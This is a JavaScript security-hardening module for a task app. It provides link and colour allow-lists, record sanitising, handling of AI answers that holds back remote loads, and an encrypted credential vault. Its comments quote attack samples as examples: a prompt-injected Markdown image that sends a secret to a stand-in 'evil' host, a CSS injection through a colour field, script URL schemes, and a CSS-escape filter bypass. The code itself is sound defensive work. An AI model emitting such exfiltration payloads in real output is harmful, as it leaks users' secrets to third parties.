/* Trellis red-team client fixes, part 1 (prefix rtc). Loaded right after js/core/storage.js, before js/core/core.js, so the secret
 * store is in place before anything reads a credential. Part 2 (UI, notices, AI rendering hooks): client-hardening.js.
 * Tests: test/redteam-client.smoke.js (RTC-xx). Findings: WEB-01..04, SUP-01..06 (docs/SECURITY-MODEL.md).
 *
 *  1. TrellisSafe.url(u) / safeUrl(u): the link allow-list (http, https, mailto, tel, obsidian:, trellis: and the app's own
 *     #routes); anything else ("javascript:", "data:", "vbscript:" …) gives "". TrellisSafe.color(c, fallback) /
 *     safeColor(c, fallback): CSS colour tokens only (#hex, rgb()/hsl() with numbers, a colour name, var(--x)), so a colour
 *     field can't carry "red;background:url(https://evil/)". TrellisSafe.cleanData(o): the same rules applied to records that
 *     arrive through sync, import or storage (colour fields dropped when invalid, script URLs in url/href fields removed).
 *  2. TrellisSafe.sha256Hex(text): Web Crypto SHA-256, the identity of shared plug-in code (js/integrations/plugins-api.js).
 *  3. TrellisSafe.aiHTML(html): AI answers (chat, AI search overview) never load a remote image by themselves: each one
 *     becomes a "load image from <host>" button (prompt-injected ![](https://evil/?d=secret) can't exfiltrate with zero
 *     clicks); links open with rel="noopener noreferrer" and show their domain; no author CSS survives (round 2, SUP-R2-01:
 *     CSS escapes such as "\75rl(" defeated a url() regex). TrellisSafe.remoteImages(md) lists the hosts any remote-load
 *     vector in Markdown / HTML would contact (images, media, frames, CSS, srcset …; the AI writer warns before inserting).
 *     TrellisSafe.css / cleanStyles / quietMedia: the CSS allow-list and the media rules the notes renderer uses
 *     (WEB-R2-01 / SUP-R2-02: js/tasks/markdown-notes.js notesMarkdownHTML, js/security/sanitizer.js scrubHTML and its DOM safety net).
 *  4. TrellisVault: secrets the browser builds used to keep in plain localStorage (self-hosted sync token, WebDAV password,
 *     Google refresh token and OAuth client secret, capture token, remembered sync-encryption keys, Trello / Microsoft /
 *     Dropbox tokens, issue-source tokens) are AES-GCM encrypted with a non-extractable key kept in IndexedDB (the scheme
 *     the AI key already uses, js/ai/ai-writer.js). Values are decrypted once into memory, so existing synchronous readers
 *     keep working through TrellisStorage.meta; meta itself (localStorage and its IndexedDB mirror), backups, exports and
 *     sync never see them. Plain values found on first load are moved in and deleted. Without IndexedDB / Web Crypto,
 *     new secrets stay in memory for the session only. Native apps keep using the OS keychain (js/platform/platform.js).
 */
"use strict";
(function () {
  if (typeof window === "undefined") return;
  const W = window;
  const IT = (k, fb, v) => (typeof LX === "function" ? LX("rtc." + k, fb, v) : String(fb).replace(/\{(\w+)\}/g, (m, n) => (v && n in v ? v[n] : m)));

  /* ======================================================================
     URL AND COLOUR ALLOW-LISTS (WEB-04)
     ====================================================================== */
  const CTRL = /[\u0000-\u0020\u007f-\u009f\u00ad\u200b-\u200f\u2028-\u202e\u2060-\u206f\ufeff]/g;
  const LINK_SCHEMES = /^(https?|mailto|tel|obsidian|trellis)$/i;
  /** A link target safe to put in href, or "". opts.schemes: a RegExp of extra allowed schemes. */
  function safeUrl(u, opts) {
    const raw = String(u == null ? "" : u).trim();
    if (!raw || !W.W13D || !W13D.safeHref(raw)) return ""; // N8: every link through W13D.safeHref (index.html); refused without it
    if (/^#[\w\-/:.%?=&~]*$/.test(raw)) return raw; // the app's own routes (#inbox, #project-x, #task/abc)
    const s = raw.replace(CTRL, "");
    const m = /^([a-z][a-z0-9+.-]*):/i.exec(s);
    if (!m) return "";
    if (LINK_SCHEMES.test(m[1]) || (opts && opts.schemes && opts.schemes.test(m[1]))) {
      if (/^https?$/i.test(m[1]) && !/^https?:\/\/[^\s/?#]+/i.test(s)) return "";
      return raw;
    }
    return "";
  }
  /** Script-capable URL ("javascript:", "vbscript:", "data:text/html" …): never kept in a stored url/href field. */
  const scriptUrl = u => { const s = String(u == null ? "" : u).replace(CTRL, "").toLowerCase(); return /^(javascript|vbscript|livescript|mocha):/.test(s) || /^data:(text\/html|application\/xhtml|text\/xml|application\/xml)/.test(s); };
  const NAMED = /^[a-z]{3,24}$/i;
  const NUM = "-?(?:\\d+(?:\\.\\d*)?|\\.\\d+)(?:%|deg|rad|turn)?"; // 3-5 numbers, each after a separator (not "12" read as 1,2)
  const FN = new RegExp(`^(?:rgba?|hsla?|hwb|lab|lch|oklab|oklch)\\(\\s*${NUM}(?:(?:\\s+(?:[,/]\\s*)?|[,/]\\s*|(?=-))${NUM}){2,4}\\s*\\)$`, "i");
  /** A CSS colour token, or `fallback` ("" by default). */
  function safeColor(c, fallback) {
    const s = String(c == null ? "" : c).trim();
    if (!s) return fallback === undefined ? "" : fallback;
    if (/^#(?:[0-9a-f]{3,4}|[0-9a-f]{6}|[0-9a-f]{8})$/i.test(s) || NAMED.test(s) || FN.test(s) || /^var\(--[a-z0-9-]{1,40}\)$/i.test(s)) return s;
    return fallback === undefined ? "" : fallback;
  }
  const COLOR_KEY = /^(color|colour)$/i;
  const URL_KEY = /^(url|href|link|src)$/i;
  /* Ids (CU-01): every "id" and reference field (projectId, parentId …) in a record or in the items of its lists, at any
     depth outside ext and _clk, is a usable id (js/core/ids.js isId), "" or a plain value; an item (or map entry) whose id is
     not goes, and so does a bad reference field. Colours and links (CU-04): an object or list where a colour or URL belongs
     goes too. */
  const REF = /^(id|(project|parent|area|section|workspace|cycle|type|bucket)Id)$/;
  const isObj = v => !!v && typeof v === "object";
  const okRef = v => v == null || v === "" || (typeof v === "string" ? TrellisIds.isId(v) : !isObj(v));
  const badCss = v => isObj(v) || (typeof v === "string" && v && !safeColor(v));
  /** Clean records in place: drop invalid colour values, script URLs, items with an unusable id and bad reference fields.
   *  Returns the number of values removed. */
  function cleanData(root, depth) {
    let n = 0; const seen = new Set();
    // zk.src is a Zettelkasten note's source (author, title, url …), not an address; its fields are still checked
    const walk = (o, d, ext, pk) => {
      if (!isObj(o) || d > 12 || seen.has(o)) return; seen.add(o);
      for (const k of Object.keys(o).reverse()) {
        const v = o[k];
        if ((!ext && ((isObj(v) && "id" in v && !okRef(v.id)) || (REF.test(k) && !okRef(v)))) || (COLOR_KEY.test(k) && badCss(v)) || (URL_KEY.test(k) && (isObj(v) ? !(pk === "zk" && k === "src" && !Array.isArray(v)) : scriptUrl(v)))) { if (Array.isArray(o)) o.splice(+k, 1); else delete o[k]; n++; }
        else if (isObj(v) && k !== "_clk") { // _clk: per-field clocks (js/sync/crdt.js): {field: hlc}, never rendered
          if (k === "tagColors") for (const t of Object.keys(v)) if (badCss(v[t])) { delete v[t]; n++; }
          walk(v, d + 1, ext || k === "ext", k);
        }
      }
    };
    walk(root, depth || 0);
    return n;
  }
  /* Field types (CU-03 / CU-05): the fields lists, rows and the engine read have their type. Numbers are finite numbers (a
     numeric text becomes one); lists are arrays (of text for tags, contexts and modules, of objects otherwise); text is text (a title
     or name that isn't becomes ""). Anything else goes. */
  const SHAPE = {
    tasks: "estimate num pushCount priority percent timeSpent order|tags contexts steps comments attachments links reminders relations activity modules|title notes status assignee due start reviewAt energy location",
    projects: "order num|tags sections views|name notes status identifier due start", pages: "order|tags|title"
  };
  /** Shape a record of coll in place (and cleanData it); false when it has no usable id (the caller drops it). */
  function shape(coll, r) {
    if (!isObj(r) || !TrellisIds.isId(r.id)) return false;
    SHAPE[coll].split("|").forEach((f, i) => f.split(" ").forEach(k => {
      let v = r[k]; if (v == null) return;
      if (!i) { if (typeof v === "string" && v.trim()) v = +v; if (typeof v === "number" && isFinite(v)) r[k] = v; else delete r[k]; }
      else if (i < 2) { const ok = x => (/^(ta|con|mod)/.test(k) ? typeof x === "string" : isObj(x) && !Array.isArray(x)); if (!Array.isArray(v)) delete r[k]; else if (!v.every(ok)) r[k] = v.filter(ok); }
      else if (typeof v !== "string") { if (/^(title|name)$/.test(k)) r[k] = ""; else delete r[k]; }
    }));
    cleanData(r);
    return true;
  }
  /** Shape every record of a collection map in place; the ones that can't be a record go. Returns how many went. */
  const shapeAll = (coll, map) => { let n = 0; if (isObj(map)) for (const id of Object.keys(map)) if (!TrellisIds.isId(id) || !shape(coll, map[id])) { delete map[id]; n++; } return n; };

  /* ======================================================================
     SHA-256 (SUP-01 / WEB-01)
     ====================================================================== */
  const subtle = () => (W.crypto && W.crypto.subtle) || null;
  /** SHA-256 of a string (UTF-8) or bytes → lowercase hex; "" when Web Crypto is missing (callers must fail closed). */
  async function sha256Hex(data) {
    const c = subtle(); if (!c) return "";
    const buf = typeof data === "string" ? new TextEncoder().encode(data) : data;
    const h = await c.digest("SHA-256", buf);
    return [...new Uint8Array(h)].map(b => b.toString(16).padStart(2, "0")).join("");
  }

  /* ======================================================================
     AI OUTPUT: NO ZERO-CLICK REMOTE LOADS (SUP-02)
     ====================================================================== */
  const hostOf = u => { try { const x = new URL(u, "https://invalid.invalid/"); return x.host === "invalid.invalid" ? "" : x.host; } catch (e) { return ""; } };
  const localImg = s => /^blob:/i.test(s) || /^data:image\/(png|jpe?g|gif|webp|bmp|avif);/i.test(s);
  const localMedia = s => /^(blob:|attachment:|data:(audio|video|image)\/)/i.test(String(s || "").trim());

  /* Inline CSS (SUP-R2-01 / WEB-R2-01). A text regex can't see through CSS escapes ("\75rl(" is url(, "image\2dset(" is
     image-set( …), so a declaration is kept only when its property is on a short layout / colour list and its value uses
     plain characters: no backslash, quotes, comments, "@", or functions other than calc() and colour functions. No value
     can then load anything, and z-index, inset or a position other than relative (overlays) never pass. Used for the
     app's own markup (KaTeX, image widths, table alignment); author CSS in notes and AI answers is removed outright. */
  const CSS_PROP = /^(?:(?:min-|max-)?(?:width|height)|vertical-align|text-align|text-indent|(?:margin|padding)(?:-(?:top|right|bottom|left))?|top|right|bottom|left|border(?:-(?:top|right|bottom|left))?(?:-(?:width|style|color))?|color|background-color|font-(?:size|weight|style)|line-height|letter-spacing|text-decoration|white-space)$/;
  const CSS_VAL = /^[#%.,+\-\w\s()/]{1,160}$/;
  /** A style attribute value → the declarations that are safe to keep ("" when none). */
  function safeCss(style) {
    const out = [];
    String(style == null ? "" : style).split(";").forEach(d => {
      const i = d.indexOf(":"); if (i < 0) return;
      const prop = d.slice(0, i).trim().toLowerCase(), val = d.slice(i + 1).trim();
      if (!(CSS_PROP.test(prop) || (prop === "position" && /^(relative|static)$/i.test(val))) || !CSS_VAL.test(val)) return;
      if ((val.match(/(?:(?<![\w-])[\w-]+)?\(/g) || []).some(f => !/^(calc|rgba?|hsla?)\($/i.test(f))) return;
      out.push(prop + ":" + val);
    });
    return out.join(";");
  }
  const under = (root, sel) => (root.matches && root.matches(sel) ? [root] : []).concat([...root.querySelectorAll(sel)]);
  /** Remove <style> elements under root and pass every style attribute through safeCss (dropped when nothing is left). */
  function cleanStyles(root) {
    let n = 0;
    under(root, "style").forEach(el => { el.remove(); n++; });
    under(root, "[style]").forEach(el => {
      const v = el.getAttribute("style"); const c = safeCss(v); if (c === v) return;
      n++; if (c) el.setAttribute("style", c); else el.removeAttribute("style");
    });
    return n;
  }
  /**
   * Remote loads in rendered Markdown other than images (WEB-R2-01 / SUP-R2-02). Audio and video stay players that fetch
   * nothing until the user presses play (preload="none", controls, no autoplay, no outside poster, outside <track> removed).
   * srcset, background, ping, lowsrc and dynsrc attributes, <input type="image">, <picture> sources and SVG <image> / <use> /
   * <feImage> pointing outside the document are removed. Images keep the designed handling (shown, no referrer:
   * client-hardening.js). → the number of changes.
   */
  function quietMedia(root) {
    let n = 0;
    under(root, "audio, video").forEach(m => {
      const own = m.getAttribute("src"); const srcs = [...m.querySelectorAll("source")].map(s => s.getAttribute("src") || "");
      const local = own ? localMedia(own) : srcs.length > 0 && srcs.every(localMedia);
      if (m.hasAttribute("autoplay")) { m.removeAttribute("autoplay"); n++; }
      if (m.hasAttribute("poster") && !localMedia(m.getAttribute("poster"))) { m.removeAttribute("poster"); n++; }
      m.querySelectorAll("track").forEach(t => { if (!localMedia(t.getAttribute("src") || "")) { t.remove(); n++; } });
      if (!local && m.getAttribute("preload") !== "none") { m.setAttribute("preload", "none"); m.setAttribute("controls", ""); n++; }
    });
    under(root, "picture source, input[type=image i], image, use, feImage").forEach(el => {
      const tag = el.localName.toLowerCase();
      if (tag === "use" || tag === "image" || tag === "feimage") { const h = el.getAttribute("href") || el.getAttribute("xlink:href") || ""; if (!h || h.startsWith("#") || (tag !== "use" && localImg(h))) return; }
      el.remove(); n++;
    });
    under(root, "[srcset], [background], [ping], [lowsrc], [dynsrc]").forEach(el => {
      ["srcset", "background", "ping", "lowsrc", "dynsrc"].forEach(a => { if (el.hasAttribute(a)) { el.removeAttribute(a); n++; } });
    });
    return n;
  }
  /** Undo CSS escapes (\75 hex and backslash-char) so the CSS allow-list sees what the browser would read (SUP-R2-01:
   * "\75rl(" was url()). */
  const cssUnescape = s => String(s).replace(/\\([0-9a-f]{1,6})\s?/gi, (m, h) => { const c = parseInt(h, 16); return c > 0 && c <= 0x10ffff ? String.fromCodePoint(c) : ""; }).replace(/\\(.)/g, "$1");
  const unq = v => String(v || "").trim().replace(/^(["'])([\s\S]*)\1$/, "$2");
  /**
   * Markdown or HTML → the hosts it would load something from whenever it is displayed (deduplicated; "?" for CSS that
   * loads from an address this can't read): images, media, frames, objects, style sheets, backgrounds, srcset, CSS url() /
   * image-set() / @import (CSS escapes decoded first) and the editor's PDF / video / audio blocks. The AI writer warns with
   * this before its text goes into a note (SUP-02, SUP-R2-01).
   */
  function remoteImages(md) {
    const out = new Set(); const s = String(md || "");
    const add = u => {
      u = unq(u).replace(/&amp;/g, "&");
      if (!u || localImg(u) || localMedia(u) || u.startsWith("#")) return false;
      if (u.startsWith("//")) u = "https:" + u;
      if (!/^[a-z][a-z0-9+.-]*:/i.test(u)) return false;
      const h = hostOf(u); if (h) out.add(h); return !!h;
    };
    s.replace(/!\[(?<!!\[[^\]]*?!\[)[^\]]*\]\(\s*<?([^)\s>]+)/g, (m, u) => { add(u); return m; });
    s.replace(/\[(?<!\[[^\]]*?\[)[^\]]*\]\(\s*<?((?![)\s>])(?:[^)\s>\]]|\](?!\())+)>?\s+"(?:pdf|video|audio)"\s*\)/gi, (m, u) => { add(u); return m; });
    s.replace(/<[a-z](?<!<[a-z][^>]*?<[a-z])[^>]*>/gi, tag => {
      const link = /^<a\b/i.test(tag);
      tag.replace(/\s(?:src|data|poster|background|lowsrc|dynsrc|href|xlink:href)\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, (m, u) => { if (!link) add(u); return m; });
      tag.replace(/\ssrcset\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, (m, v) => { unq(v).split(",").forEach(c => add(c.trim().split(/\s+/)[0])); return m; });
      if (/^<meta\b/i.test(tag)) tag.replace(/\scontent\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, (m, v) => { const u = /url\s*=\s*(\S+)/i.exec(unq(v)); if (u) add(u[1]); return m; });
      return tag;
    });
    const css = [];
    s.replace(/\sstyle\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, (m, v) => { css.push(unq(v)); return m; });
    s.replace(/<style\b(?<!<style\b[^>]*?<style\b)[^>]*>([\s\S]*?)(?:<\/style>|$)/gi, (m, v) => { css.push(v); return m; });
    css.forEach(c => {
      const d = cssUnescape(c.replace(/&quot;|&#0*34;/gi, '"').replace(/&#0*39;|&apos;/gi, "'").replace(/&amp;/g, "&"));
      d.replace(/(?:url|image-set|image|cross-fade|src)\(\s*(["']?)([^"')\s]*)|@import\s*(["'])([^"']*)/gi, (m, q, u, q2, u2) => {
        const v = u || u2 || "";
        if (!add(v) && !localImg(v) && !localMedia(v) && !v.startsWith("#")) out.add("?");
        return m;
      });
    });
    return [...out];
  }
  /** Sanitised HTML of an AI answer → the same with remote images held back and links labelled. */
  function aiHTML(html) {
    if (typeof document === "undefined") return String(html || "").replace(/<img\b(?<!<img\b[^>]*?<img\b)[^>]*>/gi, "");
    const tpl = document.createElement("template"); tpl.innerHTML = String(html == null ? "" : html);
    const root = tpl.content;
    root.querySelectorAll("img, image, picture source, video, audio, source, track, input[type=image], iframe, object, embed, link, meta, base, style").forEach(el => {
      const tag = el.tagName.toLowerCase();
      const src = el.getAttribute("src") || el.getAttribute("data") || el.getAttribute("poster") || el.getAttribute("href") || "";
      if (tag === "img" && localImg(src)) { el.removeAttribute("srcset"); el.setAttribute("referrerpolicy", "no-referrer"); return; }
      if (tag === "img" && /^https?:/i.test(src)) {
        const host = hostOf(src);
        const b = document.createElement("button"); b.type = "button"; b.className = "btn sm rtc-img-ph"; b.dataset.act = "rtc-img-load"; b.dataset.src = src;
        b.title = src.slice(0, 300); if (el.getAttribute("alt")) b.dataset.alt = el.getAttribute("alt").slice(0, 200);
        b.textContent = IT("imgHeld", "Image from {host} (not loaded). Load it", { host: host || "?" });
        el.replaceWith(b); return;
      }
      el.remove();
    });
    // SUP-R2-01: no author CSS in an AI answer at all (an escaped "\75rl(" beacon, a position:fixed overlay over the app).
    // The one exception is the markup KaTeX writes for a formula, and only declarations that pass safeCss.
    root.querySelectorAll("[style]").forEach(el => {
      const c = el.closest(".katex-html") ? safeCss(el.getAttribute("style")) : "";
      if (c) el.setAttribute("style", c); else el.removeAttribute("style");
    });
    root.querySelectorAll("[srcset], [background], [ping]").forEach(el => { el.removeAttribute("srcset"); el.removeAttribute("background"); el.removeAttribute("ping"); });
    root.querySelectorAll("a[href]").forEach(a => {
      if (a.dataset.act) return; // the app's own in-page links (citations, [[task:…]])
      const href = safeUrl(a.getAttribute("href"));
      if (!href) { a.removeAttribute("href"); return; }
      a.setAttribute("href", href); a.target = "_blank"; a.rel = "noopener noreferrer"; a.setAttribute("referrerpolicy", "no-referrer");
      const host = /^https?:/i.test(href) ? hostOf(href) : "";
      if (host && !a.textContent.toLowerCase().includes(host.toLowerCase().replace(/^www\./, ""))) {
        const d = document.createElement("span"); d.className = "rtc-dom muted"; d.textContent = " (" + host + ")"; a.appendChild(d);
      }
      a.title = href.slice(0, 300);
    });
    return tpl.innerHTML;
  }

  W.TrellisSafe = { url: safeUrl, color: safeColor, scriptUrl, cleanData, shape, shapeAll, sha256Hex, aiHTML, remoteImages, remoteHosts: remoteImages, hostOf, css: safeCss, cleanStyles, quietMedia, t: IT };
  if (typeof W.safeUrl !== "function") W.safeUrl = safeUrl;
  if (typeof W.safeColor !== "function") W.safeColor = safeColor;

  /* ======================================================================
     TRELLIS VAULT (WEB-03 / SUP-05)
     ====================================================================== */
  const VKEY = "trellis-vault-v1"; // localStorage {v: 1, items: {name: {iv, data}}} (ciphertext only)
  const lsGet = k => { try { return W.localStorage.getItem(k); } catch (e) { return null; } };
  const lsSet = (k, v) => { try { if (v == null) W.localStorage.removeItem(k); else W.localStorage.setItem(k, v); return true; } catch (e) { return false; } };
  /** Base64 of an ArrayBuffer, in 32 KB chunks so large buffers do not overflow the argument list. */
  const b64 = buf => { let s = ""; const u = new Uint8Array(buf); for (let i = 0; i < u.length; i += 0x8000) s += String.fromCharCode.apply(null, u.subarray(i, i + 0x8000)); return btoa(s); };
  const unb64 = s => Uint8Array.from(atob(s), c => c.charCodeAt(0));
  const V = { mode: "pending", cache: new Map(), pending: new Map(), ver: new Map(), stats: { migrated: 0, decrypted: 0, failed: 0 } };
  const readStore = () => { try { const o = SafeJSON.or(lsGet(VKEY), null); return o && o.items && typeof o.items === "object" ? o.items : {}; } catch (e) { return {}; } };
  const writeStore = items => lsSet(VKEY, Object.keys(items).length ? JSON.stringify({ v: 1, items }) : null);
  let keyP = null;
  /** The vault's AES-GCM 256 key: a non-extractable key kept in IndexedDB "trellis-vault" (made on first use). Cached
   * as a promise; a failure is not cached, so the next call tries again. */
  function deviceKey() {
    if (keyP) return keyP;
    keyP = new Promise((res, rej) => {
      if (!subtle() || !W.indexedDB) return rej(new Error("no crypto"));
      let r; try { r = W.indexedDB.open("trellis-vault", 1); } catch (e) { return rej(e); }
      r.onupgradeneeded = () => r.result.createObjectStore("keys");
      r.onerror = () => rej(r.error || new Error("idb"));
      r.onsuccess = () => {
        const db = r.result;
        try {
          const q = db.transaction("keys").objectStore("keys").get("device");
          q.onerror = () => rej(q.error);
          q.onsuccess = async () => {
            if (q.result) return res(q.result);
            try {
              const k = await subtle().generateKey({ name: "AES-GCM", length: 256 }, false, ["encrypt", "decrypt"]);
              const tx = db.transaction("keys", "readwrite"); tx.objectStore("keys").put(k, "device");
              tx.oncomplete = () => res(k); tx.onerror = tx.onabort = () => rej(tx.error);
            } catch (e) { rej(e); }
          };
        } catch (e) { rej(e); }
      };
    });
    keyP.catch(() => { keyP = null; });
    return keyP;
  }
  /** Encrypt a string with the device key: {iv, data} in base64 (12-byte random IV). */
  async function enc(v) { const k = await deviceKey(); const iv = W.crypto.getRandomValues(new Uint8Array(12)); const ct = await subtle().encrypt({ name: "AES-GCM", iv }, k, new TextEncoder().encode(v)); return { iv: b64(iv), data: b64(ct) }; }
  /** Decrypt an {iv, data} envelope made by enc with the device key. */
  async function dec(env) { const k = await deviceKey(); const pt = await subtle().decrypt({ name: "AES-GCM", iv: unb64(env.iv) }, k, unb64(env.data)); return new TextDecoder().decode(pt); }
  let chain = Promise.resolve();
  /** Write (or delete) one value: memory now, encrypted storage next (serialised). */
  function vset(name, value) {
    name = String(name);
    const v = value == null || value === "" ? null : String(value);
    if (v == null) V.cache.delete(name); else V.cache.set(name, v);
    V.ver.set(name, (V.ver.get(name) || 0) + 1); // a decrypt that started earlier must not overwrite this
    V.pending.set(name, (V.pending.get(name) || 0) + 1);
    const job = chain.then(async () => {
      try {
        const N = Vault.home && Vault.home(name); // the apps' keychain (platform.js), else the vault
        const inK = N && (await (v == null ? N.del(name) : N.set(name, v)).then(() => 1, () => 0));
        if (v == null || inK) { const it = readStore(); if (name in it) { delete it[name]; writeStore(it); } return true; }
        if (V.mode === "memory") return false;
        const e = await enc(v); const it = readStore(); it[name] = e; writeStore(it); return true;
      } catch (e) { V.mode = "memory"; return false; }
      finally { const n = (V.pending.get(name) || 1) - 1; if (n) V.pending.set(name, n); else V.pending.delete(name); }
    });
    chain = job.catch(() => {});
    return job;
  }
  /** Decrypt the stored vault items into memory (onlyMissing: only names not cached yet), skipping names with a pending
   * write and not overwriting a value written meanwhile; a full pass also drops cached names no longer stored (except
   * those the apps' keychain holds). */
  async function decryptAll(onlyMissing) {
    const items = readStore(); const v0 = new Map(V.ver);
    const same = name => (V.ver.get(name) || 0) === (v0.get(name) || 0) && !V.pending.has(name);
    for (const name of Object.keys(items)) {
      if (V.pending.has(name) || (onlyMissing && V.cache.has(name))) continue;
      try { const pt = await dec(items[name]); if (same(name)) V.cache.set(name, pt); V.stats.decrypted++; } catch (e) { V.stats.failed++; }
    }
    if (!onlyMissing && V.mode !== "memory") { const now = readStore(); for (const name of [...V.cache.keys()]) if (!(name in now) && !(Vault.home && Vault.home(name)) && same(name)) V.cache.delete(name); }
  }
  /* plain "trellis-secret:<name>" values (js/platform/platform.js web fallback, before this fix) → vault "pf:<name>"; plain
     "trellis-plx-pr-token:<project>" pull-request tokens (js/plane/importers.js, before wave L) → vault "plx:<project>" */
  const PLAIN_PREFIX = { "trellis-secret:": "pf:", "trellis-plx-pr-token:": "plx:" };
  /** Move every plain localStorage secret with a PLAIN_PREFIX name into the vault and remove the plain copy; resolves to
   * the number moved (0 while the vault runs in memory only). */
  async function migratePlainSecrets() {
    if (V.mode === "memory") return 0;
    let n = 0; const keys = [];
    const pre = k => Object.keys(PLAIN_PREFIX).find(x => k.startsWith(x));
    try { for (let i = 0; i < W.localStorage.length; i++) { const k = W.localStorage.key(i); if (k && pre(k)) keys.push(k); } } catch (e) { return 0; }
    for (const k of keys) { const v = lsGet(k), x = pre(k); if (v != null && v !== "") { if (await vset(PLAIN_PREFIX[x] + k.slice(x.length), v)) { lsSet(k, null); n++; } } else lsSet(k, null); }
    V.stats.migrated += n; return n;
  }
  const Vault = {
    get mode() { return V.mode; },
    stats: V.stats,
    /** Resolves once stored values are decrypted (or it is clear that they can't be). */
    ready: null,
    peek: name => (V.cache.has(String(name)) ? V.cache.get(String(name)) : null),
    async get(name) { await Vault.ready; return Vault.peek(name); },
    set: (name, v) => vset(name, v),
    del: name => vset(name, null),
    has: name => V.cache.has(String(name)),
    names: () => [...V.cache.keys()],
    /** Re-read storage (another tab changed it). */
    async reload() { await Vault.ready; await chain; await decryptAll(false); try { W.dispatchEvent(new CustomEvent("trellis-vault-change")); } catch (e) { /* nobody listens */ } },
    flush: () => chain,
    home: null,
    adopt: (name, v) => { if (!V.pending.has(name)) V.cache.set(name, v); },
  };
  Vault.ready = (async () => {
    try { await deviceKey(); V.mode = "encrypted"; } catch (e) { V.mode = "memory"; }
    if (V.mode === "encrypted") { await decryptAll(true); await migratePlainSecrets(); }
    V.loaded = true;
    return V.mode;
  })();
  W.TrellisVault = Vault;
  W.addEventListener("storage", e => { if (e.key === VKEY) Vault.reload(); });

  /* ---------- device meta: credential fields live in the vault, not in "trellis-device-v1" ---------- */
  const TS = typeof TrellisStorage !== "undefined" ? TrellisStorage : null;
  /** meta key → the fields that are secrets ("*" = the whole value). */
  const SECRET_META = { w5dServer: ["token", "devGuid", "devCred"], webdav: ["password"], w5bTrello: ["token"], gxMs: ["accessToken", "refreshToken", "token"], gxDropbox: ["accessToken", "refreshToken", "token"], gxGoogle: ["accessToken", "refreshToken", "token"], syncEncKeys: "*", gxSources: "*", deltaNodeKey: ["key"] };
  Vault.SECRET_META = SECRET_META;
  /** The secret fields of meta key k, also when k names a workspace's copy itself ("ws:<id>:deltaNodeKey", js/sync/sync-delta.js wsMeta). */
  const specOf = k => { const m = /^(ws:[^:]+:)?([\w-]+)$/.exec(String(k)); return m ? SECRET_META[m[2]] : undefined; };
  if (TS && TS.meta && !TS.meta._rtc) {
    const M = TS.meta; const g0 = M.get.bind(M), s0 = M.set.bind(M), p0 = M.patch.bind(M);
    const full = k => ((M.WS_KEYS || []).includes(k) && typeof M.wsPrefix === "function" ? M.wsPrefix() : "") + k;
    const vname = (k, f) => "meta:" + full(k) + (f ? "#" + f : "");
    M.get = function (k, def) {
      const spec = specOf(k); if (!spec) return g0(k, def);
      if (spec === "*") { const s = Vault.peek(vname(k)); if (s == null) return g0(k, def); return SafeJSON.or(s, def); }
      const v = g0(k, undefined); const add = {}; let any = false;
      for (const f of spec) { const s = Vault.peek(vname(k, f)); if (s != null) { add[f] = s; any = true; } }
      if (!any) return v === undefined ? def : v;
      return Object.assign({}, v && typeof v === "object" ? v : {}, add);
    };
    M.set = function (k, v) {
      const spec = specOf(k); if (!spec) return s0(k, v);
      if (spec === "*") { vset(vname(k), v == null ? null : JSON.stringify(v)); s0(k, undefined); return v; }
      if (v == null || typeof v !== "object") { spec.forEach(f => vset(vname(k, f), null)); return s0(k, v); }
      const copy = Object.assign({}, v);
      // like the plain meta it replaces, set() replaces the whole value: a field left out is cleared (once the vault has
      // loaded; before that, a field left out may just not have been decrypted yet, so it is kept)
      spec.forEach(f => { if (f in copy) { const x = copy[f]; vset(vname(k, f), x == null || x === "" ? null : typeof x === "string" ? x : JSON.stringify(x)); delete copy[f]; } else if (V.loaded && Vault.has(vname(k, f))) vset(vname(k, f), null); });
      s0(k, copy); return v;
    };
    M.patch = function (k, obj) { if (specOf(k)) return M.set(k, Object.assign({}, M.get(k, {}) || {}, obj)); return p0(k, obj); };
    M._rtc = true;
    /* move plain credential fields of every workspace's meta into the vault (first load after the fix, and after the
       IndexedDB mirror restored an older copy) */
    Vault.migrateMeta = function () {
      if (V.mode === "memory") return 0;
      let raw = null; try { raw = SafeJSON.or(lsGet("trellis-device-v1"), null); } catch (e) { raw = null; }
      if (!raw || typeof raw !== "object") return 0;
      let n = 0;
      for (const rk of Object.keys(raw)) {
        const m = /^(ws:[^:]+:)?([\w-]+)$/.exec(rk); const spec = m && SECRET_META[m[2]]; if (!spec) continue;
        const v = raw[rk]; if (v == null) continue;
        if (spec === "*") { if (!V.cache.has("meta:" + rk)) vset("meta:" + rk, JSON.stringify(v)); delete raw[rk]; n++; continue; }
        if (typeof v !== "object") continue;
        for (const f of spec) if (v[f] != null && v[f] !== "") { if (!V.cache.has("meta:" + rk + "#" + f)) vset("meta:" + rk + "#" + f, typeof v[f] === "string" ? v[f] : JSON.stringify(v[f])); delete v[f]; n++; }
          else if (f in v) { delete v[f]; }
      }
      if (n) { M._replace(raw); s0("rtcVault", 1); V.stats.migrated += n; }
      return n;
    };
    Vault.ready = Vault.ready.then(mode => { try { Vault.migrateMeta(); } catch (e) { /* keep going */ } return mode; });
  }

  /* ---------- the app waits (briefly) for decrypted credentials before it starts, and cleans incoming records ---------- */
  const bounded = (p, ms) => Promise.race([p, new Promise(r => setTimeout(r, ms))]);
  if (TS && typeof TS.choose === "function" && !TS.choose._rtc) {
    const c0 = TS.choose;
    TS.choose = function () {
      const store = c0.apply(this, arguments);
      if (store && typeof store.init === "function") {
        const i0 = store.init;
        store.init = async function () {
          const r = await i0.apply(this, arguments);
          try { await bounded(Vault.ready, 3000); if (Vault.migrateMeta) Vault.migrateMeta(); } catch (e) { /* start anyway */ }
          // Start only once every module has loaded. With a CSP <meta> the browser stops preloading the scripts and fetches each
          // one when the parser reaches it, so without this wait the app could become ready (and render, and accept a
          // #token= return) before later modules had registered their hooks.
          try { if (typeof document !== "undefined" && document.readyState === "loading") await bounded(new Promise(res => document.addEventListener("DOMContentLoaded", res, { once: true })), 15000); } catch (e) { /* */ }
          try { if (r) { ["tasks", "projects", "pages"].forEach(c => shapeAll(c, r[c])); cleanData(r.settings); } } catch (e) { /* */ }
          return r;
        };
      }
      return store;
    };
    TS.choose._rtc = true;
  }
})();
